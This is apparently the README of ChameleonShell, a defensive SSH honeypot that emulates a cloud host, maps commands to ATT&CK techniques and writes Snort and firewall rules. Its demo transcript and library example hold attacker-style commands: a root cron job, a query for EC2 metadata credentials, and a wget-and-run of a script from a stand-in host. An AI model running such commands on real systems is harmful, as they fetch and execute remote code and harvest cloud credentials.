# ChameleonShell

An SSH honeypot that keeps its story straight. One virtual cloud host stands behind every answer, so a file that a visitor writes is there for every other command, over SSH, SFTP and the metadata service. Each command is matched with MITRE ATT&CK techniques, and what is visible on a network becomes a firewall rule.

**Try it:** <https://krrish41.github.io/chameleonshell/lab/>. The whole engine runs in your browser; nothing you type leaves it.

[![A chameleon made of terminal text sits on a branch. Beside it: Looks like a server. Isn't one.](frontend/assets/preview.jpg)](https://krrish41.github.io/chameleonshell/)

[Platform](https://krrish41.github.io/chameleonshell/) | [Live Lab](https://krrish41.github.io/chameleonshell/lab/) | [Architecture](https://krrish41.github.io/chameleonshell/architecture/) | [Benchmarks](https://krrish41.github.io/chameleonshell/benchmarks/) | [Documentation](DOCUMENTATION.md)

```text
ubuntu@ip-172-31-18-42:~$ echo '* * * * * root /tmp/.x' > /tmp/job; stat -c '%s %a %U' /tmp/job
23 664 ubuntu
ubuntu@ip-172-31-18-42:~$ curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/
prod-eks-worker-nodes-role
ubuntu@ip-172-31-18-42:~$ wget -q http://203.0.113.4/bins/scan.sh -O /tmp/scan.sh && ls -l /tmp/scan.sh
-rw-rw-r-- 1 ubuntu ubuntu 10 Dec 25 18:00 /tmp/scan.sh

what the operator gets for the last line:
T1105 Ingress Tool Transfer
alert http $HOME_NET any -> $EXTERNAL_NET any ( msg:"CHAMELEONSHELL T1105 Ingress Tool Transfer"; flow:to_server,established;
  http_uri; content:"/bins/scan.sh",fast_pattern; http_header:field host; content:"203.0.113.4",nocase;
  classtype:trojan-activity; sid:9440170; rev:1; )
```

## What it does

- **A shell, not a table of answers.** Two interpreters, `bash` and `dash`, with pipes, loops, functions, arrays, traps, jobs and here-documents, and more than 400 commands, all on one state tree: files, users, processes, sockets, clock. Their output was compared line by line with the real shells.
- **Cloud decoys.** The EC2 metadata service with session tokens, role credentials, a Kubernetes service account and API, `aws`, `kubectl` and `docker`.
- **A real SSH server.** Terminals, single commands, SFTP and SCP. Every source address gets its own host and finds it again later. Tunnels are refused.
- **Techniques and risk.** <!--techniques-->163<!--/--> ATT&CK techniques, and a risk score that fades with every harmless command.
- **Rules.** Snort 3, ModSecurity, nftables and iptables, with every value checked before it enters a rule.
- **Records.** One line of JSON for each login, command and upload, and a recording of every terminal.
- **An optional language model** for programs that nobody has rebuilt. It can only propose a change of the state tree, and the change is checked and applied as a whole or not at all. Without one, nothing leaves the machine.

Nothing that a visitor types runs on your machine.

## Measured

Against Cowrie <!--cowrie.version-->3.1.13<!--/--> as shipped, and a real Ubuntu 22.04 as the control, all over SSH on one laptop on <!--made-->25 December 2026<!--/-->:

| | ChameleonShell | Cowrie | Ubuntu 22.04 |
|---|---|---|---|
| Consistency probes passed | <!--consistency.engine-->49 of 49<!--/--> | <!--consistency.cowrie-->34 of 49<!--/--> | <!--consistency.ubuntu-->49 of 49<!--/--> |
| Steps of an attack before the first wrong answer (mean of 6 campaigns, <!--steps.mean-->16 steps<!--/-->) | <!--depth.engine-->16.0 steps<!--/--> | <!--depth.cowrie-->5.5 steps<!--/--> | control |
| Round trip of a short command, median | <!--roundtrip.engine-->1.7 ms<!--/--> | <!--roundtrip.cowrie-->1.5 ms<!--/--> | <!--roundtrip.ubuntu-->1.2 ms<!--/--> |

The two shells give the same output, error text and exit code as the real `bash` and `dash` for <!--shells.same-->416 of 416<!--/--> scripts written to compare them. The right ATT&CK technique is among the reported ones for <!--held_out.technique-->74.9%<!--/--> of <!--held_out.scripts-->191<!--/--> public attack scripts that were kept aside while the signatures were written. The generated rules load without an error into Snort <!--rules.snort.version-->3.9.2.0<!--/-->, ModSecurity <!--rules.modsecurity.version-->2.9.5<!--/--> and nftables <!--rules.nftables.version-->1.1.7<!--/-->.

The probes and campaigns were written together with the engine. Full marks show that nothing is broken, not that a person cannot tell the difference. Method, all numbers and limits: [Benchmarks](DOCUMENTATION.md#13-benchmarks).

## Start

**With Docker:** the SSH listener on port 2222 and the web console on <http://localhost:8080>, both on this machine only.

```bash
docker compose up -d --build
ssh -p 2222 ubuntu@localhost          # any password; if it asks again, the second or third one gets in
docker compose logs ssh
docker compose exec ssh sh -c 'tail /data/events-*.jsonl'
```

`docker compose --profile compare up -d` adds Cowrie on port 2223.

**With Python** 3.13 or later:

```bash
pip install -r backend/requirements.txt
python -m backend.main                                       # web console
python -m backend.deception_engine.ssh_honeypot_server       # SSH listener
```

**As a library**, with nothing but the standard library:

```python
from backend.deception_engine import HoneypotSession
from backend.mitre_classifier import ActiveDefenseRuleSynthesizer, MITRESequenceProfiler

host, profiler = HoneypotSession("visitor"), MITRESequenceProfiler()
command = "wget -q http://203.0.113.4/bins/scan.sh -O /tmp/scan.sh && sh /tmp/scan.sh"
print(host.execute(command).terminal)
print(ActiveDefenseRuleSynthesizer.synthesize_rules(profiler.classify_command(command))["snort3"])
```

Checks: `python -m benchmarks.run --check` (seconds, no Docker). `make help` lists the rest.

## Before you open it to the internet

Everything listens on this machine only until you change it. A honeypot invites strangers: give it a machine of its own, block its outgoing connections, never publish the web console, and read [Running it on the open internet](DOCUMENTATION.md#16-running-it-on-the-open-internet) first. The records hold addresses and passwords of other people; the law on personal data applies to them.

Use it to defend systems that you are responsible for. All keys, tokens and names on the emulated host are made up and open nothing.

## Licence

[Apache License 2.0](LICENSE). The work of others that it uses is listed in the [documentation](DOCUMENTATION.md#19-work-of-others).
